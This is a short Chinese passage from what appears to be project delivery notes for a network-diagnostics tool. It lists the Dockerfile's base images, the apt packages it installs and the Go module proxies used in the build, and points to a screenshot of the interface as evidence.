8. **构建依赖网络**：Dockerfile 使用 `golang:1.27.5-bookworm`、`debian:bookworm-slim`、`apt-get install iputils-ping libcap2-bin` 和 Go 模块代理（`goproxy.cn` 优先，回退 `proxy.golang.org` / `direct`）。首次构建需要能访问这些来源；依赖版本由 `go.mod` / `go.sum` 锁定，但本交付不是离线构建包。若网络受限，请先预拉基础镜像并确保 apt/Go 代理可用。
9. **截图证据**：界面截图见 `docs/evidence/01-netops-diagnostics.png`，由 Edge 无头浏览器实际渲染。
